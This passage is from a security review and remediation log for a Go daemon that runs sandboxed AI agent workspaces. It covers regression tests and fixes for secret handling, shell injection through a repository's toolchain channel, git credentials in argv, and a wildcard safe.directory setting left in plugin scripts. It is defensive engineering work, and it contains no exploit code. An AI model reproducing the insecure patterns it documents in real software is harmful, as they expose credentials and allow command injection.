   sandbox egress.)*
3. **M4** — make the PID lock fail closed. One-line change guarding a
   destructive path (`cleanup --orphans` against a live daemon). *(Availability:
   data loss.)*
4. **M5** — move the git Authorization header out of argv. *(Security:
   credential exposure to local users.)*
5. **H5** — stop reporting timed-out provisions as succeeded. *(Correctness:
   silently broken workspaces.)*
6. **H2, H3, H4** — the background-job path: bound and relocate the tails, fix
   the cursor stall, synchronise the timer. *(Availability: memory growth, output
   loss, data race.)*
7. **M1, M7** — do not abandon running work on a probe error; bound `host.run`
   cancellation and output. *(Availability.)*
8. **M2, M6** — validate the rust channel; scope `safe.directory` to the
   workspace. *(Defense in depth.)*
9. **L1–L14** — as time permits; L2/L3/L4 are the ones with real user-visible
   consequences.

---

## Regression tests that would catch the high-severity findings

- **H1** — `TestExec_SecretIsNotAPlaceholder`: grant a secret whose value is set
  in the backing store; assert the child's environment contains that value and
  *not* `"SECRET_"+ref`. Then a `TestExec_UnknownSecretRefFailsClosed`.
- **H2** — `TestJobStorePutDoesNotRewriteAllTails`: put 50 entries with 1 MiB
  tails, then put one more; assert the bytes written for the final `Put` are
  O(one entry), not O(all). Plus `TestTerminalProcessesAreReaped`: run and finish
  N jobs in one workspace, call `PruneJobs`, assert `len(b.processes)` shrinks.
- **H3** — `TestProcessStatusCursorAdvancesPastLongLine`: a job that emits a
  200 KiB line with no newline, then a newline; poll with the cursor until the
  job is terminal and assert the full line was delivered exactly once and the
  cursor changed on every non-empty read. Also a unit test asserting
  `streamToLogForced` is reached when a chunk has no newline (this is what makes
  the dead-code condition fail the build rather than silently regress).
- **H4** — `TestStartJobTimerRace` under `-race`: start a job whose command exits
  immediately, concurrently poll `GetProcessStatus`; assert no race and assert
  that after the job is terminal no timer is left armed
  (`proc.timer == nil || !proc.timer.Stop()`).
- **H5** — `TestProvisionTimeoutIsReportedAsTimedOut`: a provisioner whose
  `Provision` succeeds but whose install `Exec` blocks past a 1-second
  `timeout_seconds`; assert the job's status is `timed_out` and exit code 124,
  and that it is **not** `succeeded`.
- **M1** — `TestExecProbeErrorKillsForegroundJob`: a transport whose probe call
  fails once; assert `Exec` returns an error **and** the job reached a terminal
  state (or a `job_id` was returned) rather than being left running.
- **M3** — `TestHostFetchIsGatedByHTTPDomains`: a plugin declaring
  `http_domains: ["allowed.example"]`; assert `host.fetch("https://other.example/x")`
  fails with the same "not in this plugin's http_domains" error `host.http`
  produces.
- **M4** — `TestAcquirePIDLockFailsClosedOnUnreadableLock`: create a lock file,
  chmod it `0000` (or point at a directory), assert `AcquirePIDLock` returns
  `ErrLocked` and the file still exists.
- **M5** — `TestGitAuthArgsKeepTokenOutOfArgv`: assert no element of the returned
  argv (or of `os.Args` of the child) contains the token or its base64 form; the
  credential must arrive via the environment.

---

## Findings that depend on code I could not read

- **M6** (system git config blast radius) — needs the jail/zone plugin's
  filesystem layout to decide whether `/usr/local/etc/gitconfig` is shared with
  the host. Not in this tree.
- **L13** (`head -c` on OpenBSD) — needs the target userland version. Not in this
  tree, and the two in-tree comments contradict each other.
- **M7 item 1** (cancellation hang) — depends on the argv that each plugin's
  `execArgs` returns (does it wrap in `sh -c`/`su -c`/`zlogin`?). The core code
  is unsafe regardless, but the severity depends on the wrapper.
- **Plugin trust boundary generally** — `host.env(name)` exposes the daemon's
  entire environment to any loaded plugin, including `MCWSD_GITLAB_TOKEN` and
  friends (`internal/script/host.go:81`). That is correct if plugins are
  operator-installed and trusted, and a serious problem if they are ever
  distributed separately. Worth an explicit statement in `PLUGINS.md`; I did not
  treat it as a finding because the trust model is stated in `main.go`.

---

## Remediation — H1–H5

Applied after the review above. Each fix is a code change plus a regression
test that fails on the old code.

### H1 — the broker now delivers a real value, or fails the call

`internal/secrets/broker.go` resolves a reference from the daemon's own
environment under a prefix (`--secret-env-prefix`, default `MCWSD_SECRET_`): a
request for `GITLAB_TOKEN` resolves `MCWSD_SECRET_GITLAB_TOKEN`. The placeholder
is gone.

- **Fail closed.** An unknown reference returns an error, so `Exec` fails and
  the caller cannot mistake "no such secret" for "delivered".
- **Not a general environment reader.** Only names carrying the prefix resolve,
  so an agent cannot ask for `MCWSD_TOKEN`, a forge token, or `PATH` by name.
- **References are validated** as environment-variable names, so a ref cannot
  smuggle `=` or a NUL into the child's environment.
- The value is resolved at grant time, revoked when the call returns, and
  scrubbed from output as before. `--secret-env-prefix` is documented in
  `README.md`, `examples/docs/config.md` and `examples/docs/api.md`.

Tests: `internal/secrets/broker_test.go` (resolution, fail-closed, prefix,
ref validation) and `internal/backend/process_test.go`
(`TestExecFailsClosedOnUnknownSecret`, `TestExecInjectsResolvedSecret`).

### H2 — bounded tails, small index writes, reaped process records

- **Retained tails are capped at 64 KiB per job** (`maxRetainedLogTailBytes`,
  32 KiB per stream), independent of `--job-log-max-bytes`. That flag still
  bounds what a job may write inside its runtime; it no longer bounds what the
  daemon keeps. Provision jobs use the same cap (`truncateLogTail`).
- **Tails live outside the JSON index.** `internal/jobs` writes each job's tail
  to `<jobs-dir>/job-logs/<id>.log` and keeps only metadata in `jobs.json`, so a
  `Put` rewrites one small tail file plus the index instead of re-serialising
  every tail of every job. Tails from an older index are migrated on load; a
  `Put` never deletes a tail (only `Remove` does), so the
  interrupt/prune paths that write back an entry read without a tail cannot
  destroy it.
- **Terminal process records are pruned** on the `PruneJobs` schedule
  (`pruneProcesses`), but only once the job is finalized *and* its tail was
  captured, so the host-side store remains the source of truth and
  `GetProcessStatus` still answers from it.

Tests: `internal/jobs/jobs_test.go`
(`TestTailIsStoredOutsideTheIndex`, `TestLegacyIndexTailIsMigrated`,
`TestPutWithoutTailKeepsExistingTail`) and
`TestPruneJobsDropsTerminalProcessRecords`.

### H3 — a long line no longer wedges the cursor

The forced-consume path triggers on any non-empty chunk that yields no complete
line, not on a size threshold `dd`'s short pipe read can never reach. Fixed in
both streams in `GetProcessStatus`.

The same change exposed a second truncation: the terminal record was emitted (and
the cursor set to `done`) on the same poll that still had output to read, which
silently dropped the rest of a chatty job's output. The stream now ends only
when a poll reads nothing and the job is terminal, so **the contract is "poll
until `cursor` is `done`"** — documented in `examples/docs/api.md`.

Tests: `TestLongLineWithoutNewlineDoesNotStallCursor` (120 KiB line, no
newline, asserts every byte arrives and the cursor advances).

### H4 — the timeout timer is installed under the lock

`startJob` assigns `proc.timer` while holding `proc.mu` and re-checks
`finalized`, `status` and `timer == nil`, so a job that finished during the
launch round-trips cannot have a timer armed for it afterwards. No field write
outside the lock remains; `-race` runs clean.

### H5 — a provision that outlives its deadline is a timeout

- `startProvisionJob` checks `jobCtx.Err()` **before** the nil-error branch, so
  a deadline that fired mid-pipeline is reported as `timed_out` rather than
  `succeeded`.
- `runProvision` treats a context error from bootstrap, install or post-create
  as fatal (a genuine non-zero exit is still tolerated), and refuses to register
  a workspace when the context is done — tearing the half-built runtime down via
  `rollbackProvision` so a timed-out provision does not leave a container
  running.
- Provision jobs now report the conventional exit codes (`124` timed out, `137`
  cancelled), matching shell jobs.

Test: `TestProvisionDeadlineReportsTimedOut` (status `timed_out`, exit code 124,
no workspace registered).

### Verification

`go build ./...`, `go vet ./...`, `gofmt -l`, `go test ./...` and
`go test -race ./internal/backend ./internal/jobs ./internal/secrets ./internal/api`
all pass.

---

## Remediation — M1–M7

Applied after the H1–H5 round, same rule: a code change plus a regression test
that fails on the old code.

### M1 — a probe error kills the foreground job instead of abandoning it

`execAsJob` now calls `cancelProcess(wsState, proc, internal.ProcessFailed)`
when `reconcileProcess` returns an error and the caller's context is still
alive, so a transient transport failure (`docker exec`/`jexec`/`ssh` hiccup, a
non-zero probe exit) tears the job down before the error is returned. Caller
cancellation keeps going through the deferred kill, which is why the new call
is skipped when `ctx.Err() != nil`.

`cancelProcess` probes before overriding state, so this cannot destroy a job
that finished in the window between the failed probe and the kill.

Test: `TestExecProbeErrorKillsForegroundJob` (a transport wrapper that fails the
state probe; asserts `Exec` returns an error *and* the job is terminal — on the
old code it stayed `queued` with `sleep 30` still running).

### M2 — repo-controlled values are validated before use

`internal/detect` now has `versionTokenRe` (`^[0-9A-Za-z._-]{1,32}$`),
`validateVersionToken` and a sentinel `errUnsafeRepoValue`. `Detect`'s
priority chain became a table so the sentinel is **propagated** instead of being
swallowed by the "try the next detector" rule: silently guessing a different
environment would hide a malformed or hostile repository.

- `rust-toolchain.toml` `channel` is validated before it is interpolated into
  the `rustup install … && cargo build` string that provisioning runs through
  `sh -c` with the network attached. The old regexp stopped at the closing
  quote, which still left `;`, `|`, `$()` and backticks available.
- `.python-version` is validated through the same helper (both the pyproject and
  the requirements.txt path), because it becomes a container image tag.

Tests: `TestDetect_Rust_RejectsShellMetacharactersInChannel`,
`TestDetect_Rust_AcceptsRealChannelNames`,
`TestDetect_Python_RejectsUnsafeVersion`,
`TestDetect_PipRequirements_RejectsUnsafeVersion`.

### M3 — `host.fetch` is on the same allow-list as `host.http`

`callState.fetch` consults `c.http` (`http_domains`) before creating a temp file
and fails closed when the plugin declares none; `download` re-checks the URL and
every redirect hop through `httpAllow.checkURL`, so the invariant in the
`host_http.go` header is true again: there is one policy object and one
`checkURL`. The artifact download is capped at 2 GiB (`fetchMaxBytes`) instead
of `0`, and the detached signature at 1 MiB.

`plugins/freebsd-jail.js` (and its `plugin-devel` source) now declares
`http_domains: ["$base-template-url"]` — the only URL it fetches — so an unset
`--base-template-url` grants nothing, and the built-in `download.freebsd.org`
path is untouched (it goes through `host.run(["fetch", …])`, which the
`binaries` list governs).

Tests: `internal/script/host_fetch_test.go` (no allow-list, host outside the
list, unlisted port, allowed download, redirect off the list, size limit,
`download` called directly with a nil policy).

### M4 — an unreadable or unparsable lock is held, not stale

`AcquirePIDLock` fails closed:

- read error → `ErrLocked` (the lock is the entire single-instance story; a
  permission mismatch or transient I/O error must not read as "the owner is
  gone", or `cleanup --orphans` destroys a live daemon's workspaces);
- non-empty content that is not a positive pid → `ErrLocked` (unknown owner);
- empty content → still reclaimed, because a crash between the `O_EXCL` create
  and the pid write leaves exactly that, and refusing it would make the daemon
  permanently unstartable;
- dead pid → still reclaimed, as before.

Tests: `TestPIDLockFailsClosedOnUnreadableLock`,
`TestPIDLockFailsClosedOnUnparsablePid`, `TestPIDLockReclaimsEmptyFile`.

### M5 — the forge token is no longer in git's argv

`gitpush.GitAuthArgs` (which returned `-c http.extraHeader=Authorization: …`)
is gone. `gitpush.GitAuthEnv(cfg, repoURL, env)` returns the environment with
git's environment-based config set
(`GIT_CONFIG_COUNT` / `GIT_CONFIG_KEY_n` / `GIT_CONFIG_VALUE_n`), which keeps
the credential out of `/proc/<pid>/cmdline` while preserving the old
properties: host-scoped to the configured forge, refused for cleartext HTTP,
per-invocation only (never written to `.git/config`), and absent when no token
is configured. A pre-existing `GIT_CONFIG_COUNT` in the daemon's environment is
extended rather than clobbered. Both call sites — `PushAndOpenMR` and
`backend.cloneRepo` — pass the resulting env to the three remote-touching git
invocations.

Caveat: environment-based config needs git ≥ 2.31. On anything older the
credential is simply not applied and the push fails with git's own auth error,
which is the fail-closed direction.

Tests: the `GitAuthEnv` suite in `internal/gitpush/gitpush_test.go` (forge token
selection, cross-host refusal, cleartext refusal, no token, `GIT_CONFIG_COUNT`
merge) plus `TestGitAuthEnv_KeepsCredentialOutOfArgv`, which scans the package's
sources so a `-c http.extraHeader=…` argument cannot quietly come back.

### M6 — `safe.directory` is scoped to the workspace

`CommitAndPR` now runs `safeDirectoryCmd(workDir)` —
`git config --global --replace-all safe.directory <workdir>` — instead of
`git config --system --add safe.directory "*"`. That stops disabling git's
dubious-ownership check for every repository in the runtime, stops growing one
duplicate entry per call, and stops a jail/zone whose system gitconfig is the
host's from mutating host-wide state. `--global` rather than `--local` because
git refuses to open the repository at all — including to write local config —
while it considers the ownership dubious.

Test: `TestSafeDirectoryCmdIsScopedToTheWorkspace` (no `--system`, no `*`,
`--replace-all`, the workspace path as the value).

**Known residual, not fixed here:** the plugin bootstrap scripts
(`docker`, `apple-container`, `freebsd-jail`, `zones`, `proxmox-lxc`) still run
`git config --system --add safe.directory '*'` inside the runtime at provision
time. That is the same issue one layer down, it is in the plugin sources rather
than the core, and the right scope differs per runtime (the agent's own `git`
use inside the workspace depends on it). It belongs with the plugin review, and
is left visible rather than silently fixed.

### M7 — `host.run` cannot outlive its call or exhaust the heap

`runHostCommand` now:

- puts the child in its own process group and kills the **group** on
  cancellation (`run_unix.go`, `//go:build unix`; a no-op build-tagged
  counterpart covers windows), so a `sh -c`/`su -c`/`zlogin` wrapper's
  grandchildren cannot survive the call or hold the output pipes open;
- sets `cmd.WaitDelay = 2s`, so even where a group kill is unavailable the pipe
  copy cannot block the provision goroutine indefinitely;
- caps stdout and stderr at 8 MiB each (`cappedBuffer`), appends an explicit
  truncation marker, and reports `truncated` in the `host.run` result and in the
  plugin type definitions — a plugin parsing half an output without knowing it
  would be worse off than one that gets a clear signal.

Behaviour note: cancellation now surfaces as `ctx.Err()` rather than as an exit
code of -1. A killed process is not a command that "ran and failed", and a
plugin should not continue a lifecycle inside a call that has already been torn
down.

Tests: `TestRunHostCommandKillsProcessGroup` (a grandchild that writes a marker
one second later; the marker must never appear, and cancellation returns in
milliseconds rather than waiting out the grandchild),
`TestRunHostCommandCapsOutput`, `TestRunHostCommandNonZeroExitStillReported`.

### Verification

`go build ./...`, `go vet ./...`, `gofmt -l .` and `go test ./...` pass.

## Remediation — L1–L14

Applied after the M1–M7 round. Same rule: a code change, plus a regression
test that fails on the old code where the old behaviour is observable from a
test at all. Two findings (L12's positional bug, L8's dead configuration) are
structural rather than behavioural, and the tests there pin the shape of the
fix instead — that is called out in place rather than glossed over.

### L1 — the artifact digest is streamed, not read whole

`verifySHA256` now opens the file, `io.Copy`s it through `sha256.New()` and
compares the hex digest, instead of `os.ReadFile` + `sha256.Sum256`. `download`
is called with `limit = 0` for artifacts, so a jail or zone template could be
arbitrarily large and was being read into the daemon heap purely to hash it.

Tests: `TestVerifySHA256StreamsTheFile` (asserts cumulative allocation stays
under a quarter of the file size while hashing a 32 MiB file — on the old code
it allocated 33.5 MB, so the test fails loudly rather than marginally),
`TestVerifySHA256DetectsMismatch`.

### L2 — an overwrite keeps the file's mode and cannot truncate

`ExecTransport.WriteFile` now writes through a sibling temp file and renames it
into place, carrying the existing file's permission bits across the replacement
with `cp -p`. Mode `0` therefore means "keep what is there" for both the
in-place case and the rename case; `Backend.WriteFile` passes `0` instead of a
hard-coded `0644`, so `PUT /workspaces/{id}/file` no longer turns a `0755`
script into a `0644` one.

Two deliberate details:

- a symlink is written *through* (`cat > "$target"`) rather than replaced, so a
  link into a mounted directory does not silently become a regular file;
- the mode is applied to the temp file before the rename, so the path never
  exists with the wrong bits.

Tests: `TestWriteFileScriptPreservesMode`, `TestWriteFileScriptExplicitMode`,
`TestWriteFileScriptLeavesNoTempFile`, `TestWriteFileScriptWritesThroughSymlink`
(these run the real shell program the transport executes),
`TestWriteFilePreservesExecutableBit` (the backend path). The backend test also
needed `localTransport.WriteFile` to model the real transport's mode semantics
instead of passing the mode straight to `os.WriteFile`, which ignores it for an
existing file — otherwise the test could not have failed on the old code.

### L3 — a SafeEdit is one targeted edit, and it is serialised

`SafeEdit` counts occurrences before replacing: zero is the existing
"pattern not found" error, more than one is a new refusal that names the count
and makes no change, and exactly one is replaced with `strings.Replace(…, 1)`.
The read-modify-write is also taken under a per-path lock (64 striped mutexes,
so the lock table is a fixed size and cannot grow for the life of the daemon).

Residual, unchanged and now documented in the method: a concurrent agent `Exec`
editing the same file inside the runtime is still last-writer-wins. The runtime
offers no file lock the daemon can take.

Tests: `TestSafeEditRefusesAmbiguousPattern` (also asserts the file was not
modified), `TestSafeEditReplacesTheSingleMatch`,
`TestSafeEditSerialisesConcurrentEdits`, `TestSafeEditReportsMissingPattern`.

### L4 — audit identity comes from a trusted proxy or from the token

`requestCaller` became a method on `Server` and consults
`--trusted-proxy` (repeatable; an address or a CIDR block). The three identity
headers are only read when the request's peer address is in that set; otherwise
the caller is recorded as `bearer_token` or `anonymous`. The default is an empty
set, so out of the box the headers are ignored — fail closed, and the daemon
says so at startup (`trusted_proxies_none`).

A malformed `--trusted-proxy` entry fails startup rather than being skipped: a
typo that quietly stopped trusting the proxy would look exactly like the feature
working. Header values are trimmed, stripped of control characters and capped at
128 bytes, because they are written to `audit.jsonl` on every request.

Tests: `TestRequestCallerIgnoresHeadersFromUntrustedPeers`,
`TestRequestCallerHonoursHeadersFromTrustedProxy` (IPv4 range, single host, IPv6
loopback), `TestRequestCallerSanitisesHeaderValues`,
`TestWithTrustedProxiesRejectsMalformedSpecs`.

### L5 — the generated loopback token goes to the operator, not the log

`internal.Log.UnsanitizedInfo("generated_token", …)` is gone. The token is
written once to stderr by `announceGeneratedToken`, with the instruction to set
`MCWSD_TOKEN` for a stable value. The log file is rotated, retained and often
shipped off-host, so a bearer token in it outlives the process that owns it;
stderr is the operator's terminal, or the supervisor's log, which is
access-controlled as a unit.

This is a mitigation, not an elimination: a supervisor that captures stderr to a
world-readable file still sees it. The durable answer is `MCWSD_TOKEN`, which
the banner says.

Tests: `TestGeneratedTokenIsAnnouncedNotLogged` (the banner contains the token;
`cmd/mcwsd` no longer contains the `generated_token` log event at all).

### L6 — the provision log is a bounded buffer, not a per-line string copy

`provisionJob.log` is a `[]byte` appended to directly, compacted in place only
when it reaches twice `--job-log-max-bytes`. Compacting on every append at the
cap would have re-created the same O(n²) copying in a different costume, so the
slack allowance is what makes the cost amortised O(1) per line while keeping a
hard ceiling of 2× the cap.

Because the compaction now rewrites the buffer in place, `provisionJobStatus`
copies the tail it returns *while holding the job lock* — handing the slice to
the caller and converting it afterwards would read bytes another goroutine is
moving. That is not hypothetical: `TestProvisionJobStatusDoesNotRaceLogCompaction`
reports a data race under `-race` against the naive version.

Tests: `TestProvisionLogIsBoundedAndCheap` (5000 lines: bounds the retained
window *and* asserts cumulative allocation stays under 20 MiB — the old code
allocated 355 MB), `TestProvisionLogKeepsTheTail` (a compaction must not cut
mid-record; the tail is parsed as newline-delimited JSON),
`TestProvisionJobStatusDoesNotRaceLogCompaction`.

### L7 — a blocking provision takes a slot like any other job

`Provision` now reserves a slot before running the blocking path: the daemon-wide
`--max-jobs-total` check and the `--capacity-max-workspaces` check happen
together, under `provMu`, and the reservation is released when the call returns.
Backgrounded provisions are already counted by their job records; a blocking one
has no record, which is why it was invisible to both gates.

`--capacity-max-workspaces` now counts live *plus* in-flight provisions in both
the pre-check and the reservation. The live count is read before `provMu` is
taken and the in-flight count under it: workspaces are only added by a provision
that already holds a slot, so `live + inflight` is conserved and the check is
exact without nesting `b.mu` under `provMu`.

Tests: `TestSyncProvisionCountsAgainstJobLimit`,
`TestSyncProvisionCountsAgainstMaxWorkspaces`, `TestSyncProvisionReleasesItsSlot`.

### L8 — the cache flags are marked reserved and the dead wiring is gone

Dependency caching was never implemented: `runProvision` hard-coded
`cacheHit = false` and never called `Manager.Get`/`Save`. What remained was a
created directory, a 10-minute eviction goroutine and two flags that looked
functional.

The `cache.Manager` is no longer constructed — `NewBackend` lost its `cacheDir`
and `maxCacheSizeGB` parameters, so the daemon no longer creates the directory or
starts the eviction loop. The flags stay (removing them would break existing
service units, several of which are documented in this tree) but their `--help`
text says "Reserved: dependency caching is not implemented", `README.md` says the
same, and the daemon logs `cache_flags_ignored` when either is explicitly set.
`internal/cache` is kept as the implementation waiting to be wired, and its tests
still pass.

Test: `TestCacheFlagsAreDocumentedAsReserved`. This is a removal, so there is no
behavioural regression to catch — the test pins that the flags still parse and
that they cannot quietly stop advertising themselves as reserved.

### L9 — a prune destroy outlives the shutdown that cancelled the prune

The per-workspace destroy now runs on
`context.WithTimeout(context.WithoutCancel(ctx), 2m)`, matching the provisioning
rollback. `--prune-interval`'s loop context is cancelled immediately before
`httpServer.Shutdown`, and a destroy that inherited it aborted mid-removal,
leaving a live runtime whose state entry was already gone — exactly the leftover
the prune exists to prevent.

Detaching the destroy does not mean the prune keeps working through a shutdown:
the loop checks `ctx.Err()` at the top of each iteration and stops starting new
destructions.

Tests: `TestPruneDestroySurvivesShutdownCancellation` (the stub cancels the prune
context from inside `DestroyByID` and then honours its own context — old code:
`removed=0 failed=1`), `TestPruneStopsStartingNewDestroysAfterCancellation` (old
code destroyed both workspaces after cancellation).

### L10 — both clone call sites terminate option parsing

`PushAndOpenMR` now builds `git clone --no-checkout -- <url> <dir>`, the same
shape `backend.cloneRepo` uses. `ValidateRepoURL` already rejects a leading dash,
so this is defence in depth — but defence in depth that only one of two call
sites has is not depth at all.

Test: `TestCloneArgsTerminateOptionParsing` scans the package's sources for a
`[]string{"clone", …}` literal without a `--`, and fails if none is found (so the
test cannot rot into a no-op).

### L11 — grants are reference-counted and expiry timers are generation-guarded

The broker now keeps a `refs` count per `(workspace, ref)` and a `timerGen`
per entry:

- a second `Grant` of the same ref shares the entry instead of replacing it, so
  the first caller's deferred `Revoke` no longer deletes the second caller's
  secret;
- `Revoke` decrements and only removes the entry on the last release;
- the expiry timer is bound to the entry *and* to the generation it was armed
  at, so a timer that fires just as the entry was re-granted recognises itself
  as stale and does nothing;
- a re-grant with a longer TTL re-arms the timer. The entry lives as long as any
  grant is entitled to it — expiring at the *earlier* deadline would revoke a
  caller's secret before the TTL it asked for, which is the same bug facing the
  other way.

`workspaceState.recordSecret`/`forgetSecret` are counted for the same reason: the
record Destroy uses to find live grants must survive until the last holder
releases it.

Tests: `TestGrantIsReferenceCounted`, `TestStaleTimerDoesNotRevokeNewerGrant`,
`TestExpiryStillWorks`, `TestRevokeAllDropsEveryReference`.

### L12 — the root check belongs to the commands that touch state

`main()` no longer exits before cobra runs. `requireNonRoot` is called from the
`RunE` of `daemon` and `cleanup`; `version`, `token` and `status` run as root,
which is what an operator needs when diagnosing why the daemon will not start.

`isRoot` reads through a package variable so a test can simulate a root
invocation without being root.

Tests: `TestRequireNonRoot`, `TestRootCheckDoesNotBlockReadOnlyCommands`,
`TestStateMutatingCommandsRefuseRoot`, and `TestRootCheckIsNotInMain`, which
inspects `main()`'s source — the bug was positional, and a unit test cannot call
`main()`, so the shape of the fix is what gets pinned.

### L13 — one definition of "read at most N bytes, portably"

Both call sites now go through `internal.CapReadCommand(limit)`, which renders a
`dd bs=… count=…` invocation. The two comments that contradicted each other are
gone; the surviving one says why `dd` and where the short-block behaviour comes
from.

This does not settle whether OpenBSD's `head(1)` has `-c` — it removes the need
to know. `dd` with POSIX `bs`/`count` is available on every userland mcwsd
targets, and the job-stream tail already relied on it.

Tests: `TestCapReadCommandUsesDdBlocks`, `TestCapReadCommandActuallyCaps` (runs
the rendered command against `/dev/zero`), and `TestReadCapHasOneDefinition`,
which fails if `head -c` or a bare `dd bs=` reappears anywhere in `internal/`,
`internal/script` or `internal/backend`.

### L14 — the error boundary is a decision, and it is now written down

Every `http.Error(w, err.Error(), 500)` goes through `Server.writeBackendError`,
which logs the full error (host paths, container names, raw git stderr) with the
request's correlation ID and returns the message to the caller with URL userinfo
stripped.

The decision, stated plainly: the API's callers are authenticated agents inside
the trust boundary, and several operations document the error text *as* the
answer — safe-edit says whether the pattern was found, commit-and-pr says whether
the branch already exists. Replacing that with a generic 500 would remove the
only signal the agent has and would break a documented contract. What changes is
that the choice is explicit, the full detail always reaches the operator tagged
with the same correlation ID the response carries, and a credential embedded in
a remote URL can no longer be echoed back.

Tests: `TestWriteBackendErrorRedactsURLCredentials` (https and ssh userinfo, and
a message with no URL at all), `TestWriteBackendErrorLogsFullDetail`.

### Verification

`go build ./...`, `go vet ./...`, `gofmt -l cmd internal pkg` (clean),
`go test ./...`, `go test -race` on `internal/secrets`, `internal/api` and
`internal/script`, and `GOOS` cross-builds for windows, freebsd, openbsd, netbsd,
solaris, darwin and linux all pass. No TypeScript or plugin sources were touched
in this round.
